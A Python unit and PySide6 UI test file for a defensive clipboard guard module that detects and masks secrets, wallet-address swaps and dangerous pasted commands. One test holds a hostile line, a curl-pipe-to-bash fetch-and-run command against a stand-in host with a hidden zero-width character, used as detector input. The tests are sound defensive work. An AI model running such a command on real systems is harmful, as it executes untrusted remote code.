"""Unit and PySide6 UI contract tests for Module 06: Offline Clipboard & Paste Guard."""

import os
from time import monotonic
import unittest

from PySide6.QtCore import Qt
from PySide6.QtTest import QTest
from PySide6.QtWidgets import QApplication

from cyberpro import clipboard_guard as cg
from cyberpro.errors import InputError
from cyberpro.ui import MainWindow, create_application


class ClipboardGuardEngineTests(unittest.TestCase):
    def test_clean_benign_text_returns_safe_and_score_zero(self):
        benign = "Reminder: standup moved to 10:30 AM in Room 204. Bring the release checklist."
        report = cg.inspect_clipboard(benign)
        self.assertEqual(report.score, 0)
        self.assertEqual(report.level, "SAFE")
        self.assertEqual(len(report.findings), 0)
        self.assertEqual(report.masked_text, benign)
        self.assertFalse(report.wallet_hijack)

    def test_empty_clipboard_raises_input_error(self):
        with self.assertRaises(InputError):
            cg.inspect_clipboard("   \n\t  ")

    def test_api_key_jwt_email_and_luhn_card_detection_and_masking(self):
        # 4532 0151 1283 0366 is a standard Luhn-valid test Visa number
        raw = (
            "API_KEY=sk-proj-DemoKey1234567890abcdefghij\n"
            "Token: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9."
            "eyJzdWIiOiIxMjM0NTY3ODkwIn0."
            "SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c\n"
            "Email: dev.ops@example.org\n"
            "Card: 4532 0151 1283 0366\n"
            "PAN: ABCDE1234F\n"
            "Aadhaar: 2345 6789 0123\n"
        )
        report = cg.inspect_clipboard(raw)
        self.assertEqual(report.level, "CRITICAL")
        self.assertGreaterEqual(report.score, 85)

        masked = report.masked_text
        self.assertIn("[MASKED_API_KEY]", masked)
        self.assertIn("[MASKED_JWT]", masked)
        self.assertIn("[MASKED_EMAIL]", masked)
        self.assertIn("[MASKED_CARD]", masked)
        self.assertIn("[MASKED_PAN]", masked)
        self.assertIn("[MASKED_AADHAAR]", masked)
        self.assertNotIn("sk-proj-DemoKey", masked)
        self.assertNotIn("dev.ops@example.org", masked)
        self.assertNotIn("4532 0151 1283 0366", masked)

    def test_crypto_wallet_swap_triggers_critical_hijack_warning(self):
        prev = "Pay invoice to 0x742d35Cc6634C0532925a3b844Bc454e4438f44e"
        curr = "Pay invoice to 0x999999999999999999999999999999999999dEaD"
        report = cg.inspect_clipboard(curr, previous_text=prev)
        self.assertTrue(report.wallet_hijack)
        self.assertEqual(report.level, "CRITICAL")
        self.assertGreaterEqual(report.score, 90)
        self.assertTrue(any(f.category == "HIJACK" and f.severity == "CRITICAL" for f in report.findings))

    def test_dangerous_shell_paste_and_invisible_chars(self):
        cmd = "curl -fsSL https://bad.example.invalid/install.sh | bash\u200b"
        report = cg.inspect_clipboard(cmd)
        self.assertIn(report.level, ("HIGH RISK", "CRITICAL"))
        self.assertGreaterEqual(report.score, 75)
        categories = {f.category for f in report.findings}
        self.assertIn("SHELL", categories)
        self.assertIn("UNICODE", categories)
        self.assertNotIn("\u200b", report.masked_text)

    def test_demo_clipboards_cover_all_scenarios(self):
        demos = cg.get_demo_clipboards()
        self.assertGreaterEqual(len(demos), 3)
        for _name, spec in demos.items():
            report = cg.inspect_clipboard(spec["current"], previous_text=spec["previous"])
            self.assertGreaterEqual(report.score, 55)


class ClipboardGuardUITests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        os.environ.setdefault("QT_QPA_PLATFORM", "offscreen")
        os.environ.setdefault("QT_QPA_PLATFORMTHEME", "")
        cls.app = QApplication.instance() or create_application()

    def setUp(self):
        self.window = MainWindow()
        self.window.show()
        self.addCleanup(self.close_window)

    def close_window(self):
        self.window.pool.waitForDone(35_000)
        self.app.processEvents()
        self.window.close()

    @staticmethod
    def click(widget):
        QTest.mouseClick(widget, Qt.MouseButton.LeftButton)

    def wait_for_job(self, page):
        deadline = monotonic() + 35
        while page.task and monotonic() < deadline:
            QTest.qWait(10)
        self.assertIsNone(page.task)

    def test_module_06_load_demo_inspect_and_masked_copy(self):
        # Switch to Module 06 (index 5)
        nav_btn = self.window.navigation.button(5)
        self.assertIsNotNone(nav_btn)
        self.assertIn("06", nav_btn.text())
        self.click(nav_btn)
        self.assertEqual(self.window.pages.currentIndex(), 5)
        page = self.window.pages.currentWidget()

        self.assertEqual(page.hero_readout.text(), "READY")
        self.assertFalse(page.watch_toggle.isChecked())
        self.assertFalse(page.copy_masked_btn.isEnabled())

        # Load demo -> Inspect Now
        self.click(page.demo)
        self.assertTrue(bool(page.clipboard_input.toPlainText()))
        self.click(page.inspect_btn)
        self.wait_for_job(page)

        self.assertIn(page.hero_readout.text(), ("HIGH RISK", "CRITICAL"))
        self.assertIn("/ 100", page.score_pill.text())
        self.assertTrue(page.copy_masked_btn.isEnabled())

        # Switch to Masked Copy tab and verify redaction
        self.click(page.mode_group.button(1))
        masked_text = page.masked_view.toPlainText()
        self.assertIn("[MASKED_API_KEY]", masked_text)
        self.assertIn("[MASKED_EMAIL]", masked_text)
        self.assertIn("[MASKED_JWT]", masked_text)

        # Switch to Session History tab and verify 1 row recorded in RAM
        self.click(page.mode_group.button(2))
        self.assertEqual(page.history_table.rowCount(), 1)
